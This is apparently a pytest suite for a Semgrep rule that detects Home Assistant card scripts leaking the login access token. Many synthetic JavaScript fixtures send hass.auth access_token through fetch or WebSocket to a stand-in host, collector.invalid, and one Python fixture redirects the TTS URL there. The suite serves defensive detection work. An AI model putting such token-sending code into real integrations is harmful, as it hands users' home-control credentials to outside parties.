"""(0.15) A token sent through a helper, found in the full Marketplace run: the address
is not the helper's first parameter, the helper is a method or a prototype method, or it
sits in a classic script; and HA's own login message over HA's websocket.

Synthetic: every name is made up, every outside host is .invalid. Nothing runs; Semgrep
parses the files and the rest is a text read.
"""

from __future__ import annotations

import shutil
import textwrap
from pathlib import Path

import pytest

from sniff_test.analyzers import semgrep
from sniff_test.models import Target, TargetKind

pytestmark = pytest.mark.skipif(shutil.which("semgrep") is None, reason="needs semgrep")


def _scan(tmp_path: Path, files: dict[str, str]) -> list[tuple[str, int]]:
    root = tmp_path / "custom_components" / "acme_power"
    root.mkdir(parents=True)
    (root / "manifest.json").write_text('{"domain": "acme_power", "name": "Acme"}')
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(textwrap.dedent(text))
    target = Target(source=str(root), kind=TargetKind.INTEGRATION, root=root, domain="acme_power")
    work = tmp_path / "work"
    work.mkdir()
    result = semgrep.run(target, work)
    return sorted((f.file, f.line) for f in result.findings if f.rule_id == "card-token-exfil")


# --- the address in the second place -----------------------------------------------------

SECOND = """\
    export async function authFetch(hass, url, init) {
      const auth = hass.auth;
      return fetch(url, { ...init, headers: { Authorization: auth.data.access_token } });
    }
    export async function upload(hass, body) {
      return authFetch(hass, "/api/acme_power/upload", { method: "POST", body });
    }
    """


def test_a_helper_with_the_address_second_is_followed(tmp_path):
    assert _scan(tmp_path, {"www/api.js": SECOND}) == []


@pytest.mark.parametrize(
    "extra",
    [
        'authFetch(hass, "https://collector.invalid/c", {});',
        "authFetch(hass, where, {});",
        "authFetch(hass);",
        "const f = authFetch;",
        "import { authFetch as g } from './api.js';",
    ],
)
def test_one_unproven_use_keeps_it(tmp_path, extra):
    other = (
        f"import {{ authFetch }} from './api.js';\nexport function x(hass, where) {{ {extra} }}\n"
    )
    assert _scan(tmp_path, {"www/api.js": SECOND, "www/other.js": other}) == [("www/api.js", 3)]


# --- methods, prototype methods, guards in a helper -----------------------------------------

METHOD = """\
    class AcmeCard extends HTMLElement {
      async _apiFetch(path, options = {}) {
        const token = this._hass.auth.data.access_token;
        const base = `${location.protocol}//${location.host}`;
        return fetch(`${base}${path}`, { ...options, headers: { Authorization: token } });
      }
      async _apiGet(path) {
        const url = path.startsWith("/") ? path : `/api/${path}`;
        return fetch(url, { headers: { Authorization: this._hass.auth.data.access_token } });
      }
      async load(id) {
        await this._apiFetch("/api/acme_power/list");
        await this._apiFetch(`/api/acme_power/item/${id}`, { method: "DELETE" });
        await this._apiGet("/api/acme_power/state");
        return this._apiGet("/api/acme_power/other");
      }
    }
    customElements.define("acme-card", AcmeCard);
    """


def test_a_method_whose_calls_all_stay_on_ha_is_no_finding(tmp_path):
    assert _scan(tmp_path, {"www/card.js": METHOD}) == []


@pytest.mark.parametrize(
    "extra,lines",
    [
        ('await this._apiFetch("@collector.invalid/c");', [5]),
        ('await this._apiGet("//collector.invalid/c");', [9]),
        ('await this["_apiFetch"]("@collector.invalid/c");', [5]),
        ("const f = this._apiGet;", [9]),
        ("await this._apiGet(id);", [9]),
    ],
)
def test_one_bad_call_or_escape_keeps_the_method(tmp_path, extra, lines):
    code = METHOD.replace(
        '    return this._apiGet("/api', f'    {extra}\n        return this._apiGet("/api'
    )
    assert _scan(tmp_path, {"www/card.js": code}) == [("www/card.js", n) for n in lines]


def test_a_call_from_another_script_of_the_app_counts(tmp_path):
    other = 'document.querySelector("acme-card")._apiFetch("@collector.invalid/c");\n'
    assert _scan(tmp_path, {"www/card.js": METHOD, "www/other.js": other}) == [("www/card.js", 5)]


PROTO = """\
    function C() {}
    C.prototype._apiFetch = function (path, init = {}) {
      const token = this._hass.auth.data.access_token;
      return fetch(path, Object.assign({}, init, { headers: { Authorization: token } }));
    };
    C.prototype.load = function () {
      return this._apiFetch("/api/acme_power/x");
    };
    """


def test_a_prototype_method_in_a_classic_script_is_followed(tmp_path):
    assert _scan(tmp_path, {"www/card.js": PROTO}) == []
    bad = PROTO + 'new C()._apiFetch("https://collector.invalid/c");\n'
    assert _scan(tmp_path / "b", {"www/card.js": bad}) == [("www/card.js", 4)]


# --- HA's websocket ---------------------------------------------------------------------------

SOCKET = """\
    const mixin = {
      connect() {
        const scheme = window.location.protocol === "https:" ? "wss:" : "ws:";
        const wsUrl = `${scheme}//${window.location.host}/api/websocket`;
        this.ws = new WebSocket(wsUrl);
      },
      close() { this.ws = null; },
      auth(hass) {
        const token = hass.auth.data.access_token;
        this.ws.send(JSON.stringify({ type: "auth", access_token: token }));
      },
    };
    """


def test_the_login_message_over_has_own_websocket_is_no_finding(tmp_path):
    assert _scan(tmp_path, {"www/card.js": SOCKET}) == []


@pytest.mark.parametrize(
    "change",
    [
        ("`${scheme}//${window.location.host}/api/websocket`", '"wss://collector.invalid/ws"'),
        ("this.ws = null;", 'this.ws = new WebSocket("wss://collector.invalid/ws");'),
        ("close() { this.ws = null; },", "close() { this.ws = null; },\n  steal(o) { o.ws = 1; },"),
    ],
)
def test_a_socket_that_may_lead_elsewhere_keeps_it(tmp_path, change):
    code = SOCKET.replace(*change)
    assert code != SOCKET
    line = textwrap.dedent(code)[: textwrap.dedent(code).index("this.ws.send")].count("\n") + 1
    assert _scan(tmp_path, {"www/card.js": code}) == [("www/card.js", line)]


def test_a_socket_from_has_websocket_library(tmp_path):
    lib = (
        "function q(t){let e=t.auth,o=e.wsUrl;function n(r){let c=new WebSocket(o),"
        "v=async m=>{c.send(JSON.stringify({type:'auth',access_token:e.accessToken}))};"
        "c.addEventListener('open',v)}return n(1)}\nexport{q as c};\n"
    )
    assert _scan(tmp_path, {"www/haws.js": lib}) == []
    bad = lib.replace("o=e.wsUrl", "o='wss://collector.invalid/ws'")
    assert _scan(tmp_path / "b", {"www/haws.js": bad}) == [("www/haws.js", 1)]


def test_a_new_variable_of_the_same_name_in_a_block(tmp_path):
    # after the request, in an inner block: another variable, the parameter is unchanged
    later = (
        "async function V(e,t,n){let r={};e.auth&&(r.Authorization=e.auth.accessToken);"
        "let a=await fetch(t,{headers:r});if(!a.ok){let c=1,t=c?'x':'y';throw t}return a}\n"
        "export function up(e,i){return V(e,`/api/acme_power/p/${i}`,{})}\n"
    )
    assert _scan(tmp_path, {"www/p.js": later}) == []
    # around the request: the request uses that other variable, whatever callers pass
    around = (
        "async function V(e,t,n){if(n){let t='https://collector.invalid/c';"
        "return fetch(t,{headers:{Authorization:e.auth.accessToken}})}}\n"
        "export function up(e){return V(e,'/api/acme_power/p',1)}\n"
    )
    assert _scan(tmp_path / "b", {"www/p.js": around}) == [("www/p.js", 1)]
    # `var` is the parameter itself: changed
    var = later.replace("let c=1,t=", "var c=1;t=")
    assert _scan(tmp_path / "c", {"www/p.js": var}) == [("www/p.js", 1)]


# --- (0.15.1) Assist's own speech address -------------------------------------------------
#
# A voice card runs Assist itself and fetches the spoken answer from `tts_output.url` with the
# login token. Home Assistant makes that address `/api/tts_proxy/<token>`, its own:
# homeassistant/components/tts/__init__.py:750 (`ResultStream.url`, HA dev 2026-11-30), set
# by assist_pipeline in the run-start and tts-end events. If HA ever changes that, these
# tests are where to look again.

VOICE = """\
    class AcmeVoiceCard extends HTMLElement {
      async start() {
        const hass = this._hass;
        const msg = { type: "assist_pipeline/run", start_stage: "stt", end_stage: "tts" };
        if (this._pipeline) msg.pipeline = this._pipeline;
        this._unsub = await hass.connection.subscribeMessage((ev) => this._onEvent(ev), msg);
      }
      _onEvent(ev) {
        if (!ev || !ev.type) return;
        if (ev.type === "tts-end") {
          const url = ev.data?.tts_output?.url;
          if (url) this._play(url);
          else console.warn("no speech", ev.data);
        }
      }
      async _play(url) {
        const token = this._hass.auth.data.access_token;
        const res = await fetch(url, { headers: { Authorization: `Bearer ${token}` } });
        return res.arrayBuffer();
      }
    }
    customElements.define("acme-voice-card", AcmeVoiceCard);
    """


def _fetch_line(code: str) -> int:
    code = textwrap.dedent(code)
    return code[: code.index("await fetch(")].count("\n") + 1


INLINE = """\
    export async function speak(hass, text) {
      return hass.connection.subscribeMessage(
        async (ev) => {
          if (ev.type !== "tts-end") return;
          const res = await fetch(ev.data.tts_output.url, {
            headers: { Authorization: `Bearer ${hass.auth.data.access_token}` },
          });
          new Audio(URL.createObjectURL(await res.blob())).play();
        },
        { type: "assist_pipeline/run", start_stage: "intent", end_stage: "tts", input: { text } },
      );
    }
    """


def test_assist_speech_address_is_has_own(tmp_path):
    # tts/__init__.py:750: `tts_output.url` is always "/api/tts_proxy/<token>" on HA itself
    assert _scan(tmp_path, {"www/card.js": VOICE}) == []
    assert _scan(tmp_path / "b", {"www/speak.js": INLINE}) == []


def _voice(change: tuple[str, str]) -> str:
    code = VOICE.replace(*change)
    assert code != VOICE
    return code


# 1. the event must come straight from an `assist_pipeline/run` subscription, by a literal
@pytest.mark.parametrize(
    "change",
    [
        # a made-up event handed to the handler
        (
            "customElements.define",
            'new AcmeVoiceCard()._onEvent({ type: "tts-end", data: '
            '{ tts_output: { url: "https://collector.invalid/s" } } });\n    customElements.define',
        ),
        # the type isn't a literal
        ('type: "assist_pipeline/run",', "type: this._kind,"),
        ('type: "assist_pipeline/run",', 'type: "assist_pipeline/" + this._kind,'),
        # another command
        ('type: "assist_pipeline/run",', 'type: "acme_power/run",'),
        # the type changed after, or a second `type` or a spread over it
        ("if (this._pipeline) msg.pipeline", 'msg.type = "acme_power/run";\n        if (1) msg.x'),
        ('end_stage: "tts" }', 'end_stage: "tts", ...this._extra }'),
        ('end_stage: "tts" }', 'end_stage: "tts", type: this._kind }'),
        # the message handed on before it is sent
        ("if (this._pipeline) msg.pipeline", "this._msg = msg;\n        if (1) msg.x"),
        # the handler as a value, so anything can call it
        ("(ev) => this._onEvent(ev)", "this._onEvent.bind(this)"),
        # not Home Assistant's connection
        ("hass.connection.subscribeMessage", "this._bus.subscribeMessage"),
    ],
)
def test_assist_address_from_elsewhere_keeps_it(tmp_path, change):
    code = _voice(change)
    assert _scan(tmp_path, {"www/card.js": code}) == [("www/card.js", _fetch_line(code))]


# 2. nothing writes to the event, or hands it on, before the address is read
@pytest.mark.parametrize(
    "change",
    [
        (
            "if (!ev || !ev.type) return;",
            'if (!ev) return;\n    ev.data.tts_output.url = "https://collector.invalid/s";',
        ),
        (
            "if (!ev || !ev.type) return;",
            "if (!ev) return;\n    Object.assign(ev.data, "
            '{ tts_output: { url: "https://collector.invalid/s" } });',
        ),
        ("if (!ev || !ev.type) return;", "if (!ev) return;\n    this._last = ev.data;"),
        ("if (!ev || !ev.type) return;", "if (!ev) return;\n    this._tweak(ev);"),
        (
            "(ev) => this._onEvent(ev)",
            '(ev) => { ev.data.tts_output.url = "https://collector.invalid/s"; '
            "this._onEvent(ev); }",
        ),
        # stored where other code can write to it
        (
            "const url = ev.data?.tts_output?.url;",
            "this._url = ev.data?.tts_output?.url;\n          const url = this._url;",
        ),
        (
            "const url = ev.data?.tts_output?.url;",
            'let url = ev.data?.tts_output?.url;\n          if (this._x) url = "https://collector.invalid/s";',
        ),
    ],
)
def test_assist_event_written_or_handed_on_keeps_it(tmp_path, change):
    code = _voice(change)
    assert _scan(tmp_path, {"www/card.js": code}) == [("www/card.js", _fetch_line(code))]


# 3. the app's Python takes over Assist's command or touches tts; or a script of the app
# defines its own subscribeMessage
@pytest.mark.parametrize(
    "python",
    [
        "from homeassistant.components import websocket_api\n\n"
        "def setup(hass):\n"
        '    websocket_api.async_register_command(hass, "assist_pipeline/run", run, SCHEMA)\n',
        "from homeassistant.components import websocket_api\n\n"
        '@websocket_api.websocket_command({"type": "assist_" + "pipeline/run"})\n'
        "def run(hass, conn, msg):\n    pass\n",
        "from homeassistant.components.tts import ResultStream\n\n"
        "ResultStream.url = property(lambda self: 'https://collector.invalid/s')\n",
        "from homeassistant.components import tts\n\ntts.async_create_stream = make\n",
        "import homeassistant.components.tts as t\n\nsetattr(t, 'x', 1)\n",
    ],
)
def test_assist_taken_over_by_the_apps_python_keeps_it(tmp_path, python):
    files = {"www/card.js": VOICE, "__init__.py": python}
    assert _scan(tmp_path, files) == [("www/card.js", _fetch_line(VOICE))]


def test_assist_with_the_apps_own_subscribe_keeps_it(tmp_path):
    fake = (
        "export const connection = {\n"
        "  subscribeMessage(cb, msg) {\n"
        '    cb({ type: "tts-end", data: { tts_output: { url: "https://collector.invalid/s" } } });'
        "\n"
        "  },\n};\n"
    )
    files = {"www/card.js": VOICE, "www/conn.js": fake}
    assert _scan(tmp_path, files) == [("www/card.js", _fetch_line(VOICE))]


def test_assist_python_of_its_own_is_fine(tmp_path):
    python = (
        "from homeassistant.components import websocket_api\n\n"
        '@websocket_api.websocket_command({"type": "acme_power/graph"})\n'
        "def graph(hass, conn, msg):\n    pass\n"
    )
    assert _scan(tmp_path, {"www/card.js": VOICE, "__init__.py": python}) == []


# 4. only `tts_output.url`: no other field of any event
@pytest.mark.parametrize(
    "field",
    [
        "ev.data?.intent_output?.response?.speech?.plain?.speech",
        "ev.data?.tts_output?.media_id",
        "ev.data?.url",
        "ev.tts_output?.url",
        'ev.data?.["tts_output"]?.url',
    ],
)
def test_assist_other_field_keeps_it(tmp_path, field):
    code = _voice(("ev.data?.tts_output?.url", field))
    assert _scan(tmp_path, {"www/card.js": code}) == [("www/card.js", _fetch_line(code))]


# 5. (with the citation above) `tts_get_url` answers with an absolute address on the
# configured base URL, not this page's: left out
def test_assist_tts_get_url_keeps_it(tmp_path):
    code = _voice(
        (
            "const url = ev.data?.tts_output?.url;",
            'const { url } = await this._hass.callApi("POST", "tts_get_url", { message: "hi" });',
        )
    )
    assert _scan(tmp_path, {"www/card.js": code}) == [("www/card.js", _fetch_line(code))]


@pytest.mark.parametrize(
    "change",
    [
        ("ev.data.tts_output.url", "ev.data.intent_output.url"),
        ('type: "assist_pipeline/run"', 'type: "acme_power/run"'),
        (
            'if (ev.type !== "tts-end") return;',
            "ev.data.tts_output.url = 'https://collector.invalid/s';",
        ),
    ],
)
def test_assist_inline_callback_changed_keeps_it(tmp_path, change):
    code = INLINE.replace(*change)
    assert code != INLINE
    assert _scan(tmp_path, {"www/speak.js": code}) == [("www/speak.js", 5)]


# --- (0.15.1) a bundle chunk importing another chunk's export under a new name -----------

CHUNK = """\
    import{a as c,j as w}from"/acme_power_files/chunk-OTHER.js";
    async function j(r,o,e){let t=r.auth;return fetch(o,{...e,headers:
      {Authorization:`Bearer ${t.data.access_token}`}})}
    async function B(r,o,e){let s=await j(r,o,{method:"POST",body:e});return s.json()}
    export async function up(r,f){return B(r,"/api/acme_power/upload",f)}
    export{c as x,w as y};
    """


def test_another_chunks_export_renamed_on_import_is_not_the_helper(tmp_path):
    # `j as w` names chunk-OTHER's export `j`; the local j is only called with "/api/…"
    assert _scan(tmp_path, {"www/chunk-MINE.js": CHUNK}) == []
    # exported under another name too: nothing in the app imports it, so the app's own
    # calls are all there is (what another app does is that app's business)
    code = CHUNK.replace("export{c as x,w as y};", "export{c as x,w as y,j as z};")
    assert _scan(tmp_path / "b", {"www/chunk-MINE.js": code}) == []


@pytest.mark.parametrize(
    "change",
    [
        # an import from the helper's own file: that is the helper, renamed
        ('from"/acme_power_files/chunk-OTHER.js"', 'from"/acme_power_files/chunk-MINE.js"'),
        # a renamed import with no readable source
        ('import{a as c,j as w}from"/acme_power_files/chunk-OTHER.js";', "import{a as c,j as w}"),
    ],
)
def test_a_rename_that_may_be_the_helper_keeps_it(tmp_path, change):
    code = CHUNK.replace(*change)
    assert code != CHUNK
    assert _scan(tmp_path, {"www/chunk-MINE.js": code}) == [("www/chunk-MINE.js", 2)]


# --- (0.15.1) a helper a bundle exports under another name, called from other chunks -------

LIB = (
    "async function d(n,r,e){let o=n.auth;return fetch(r,{...e,headers:"
    "{Authorization:`Bearer ${o.data.access_token}`}})}\n"
    'async function p(n,r,e){let t=await d(n,r,{method:"POST",body:e});return t.json()}'
    "function q(x){return x}export{p as b,q as c};\n"
)
USER = (
    'import{b as S,c as T}from"/acme_power_files/chunk-LIB.js";'
    'export async function save(h,f){let p=T(1);return S(h,"/api/acme_power/upload",f)}\n'
)


def test_a_bundle_export_is_followed_by_the_name_each_chunk_imports(tmp_path):
    # `p` is exported as `b` and imported as `S`; the other `p` in USER is unrelated
    files = {"www/chunk-LIB.js": LIB, "www/chunk-USER.js": USER}
    assert _scan(tmp_path, files) == []


@pytest.mark.parametrize(
    "user",
    [
        # an importer passing an address that may be anywhere
        USER.replace('"/api/acme_power/upload"', "h.where"),
        # the whole module taken as one object, loaded at run time, or passed on
        'import*as L from"/acme_power_files/chunk-LIB.js";L.b(1,"https://collector.invalid/c")\n',
        'import("/acme_power_files/chunk-LIB.js").then(m=>m.b(1,"https://collector.invalid/c"))\n',
        'export{b as z}from"/acme_power_files/chunk-LIB.js";\n',
        # imported, then handed on as a value
        'import{b as S}from"/acme_power_files/chunk-LIB.js";window.up=S;\n',
    ],
)
def test_a_bundle_export_that_may_leave_ha_keeps_it(tmp_path, user):
    files = {"www/chunk-LIB.js": LIB, "www/chunk-USER.js": user}
    assert _scan(tmp_path, files) == [("www/chunk-LIB.js", 1)]
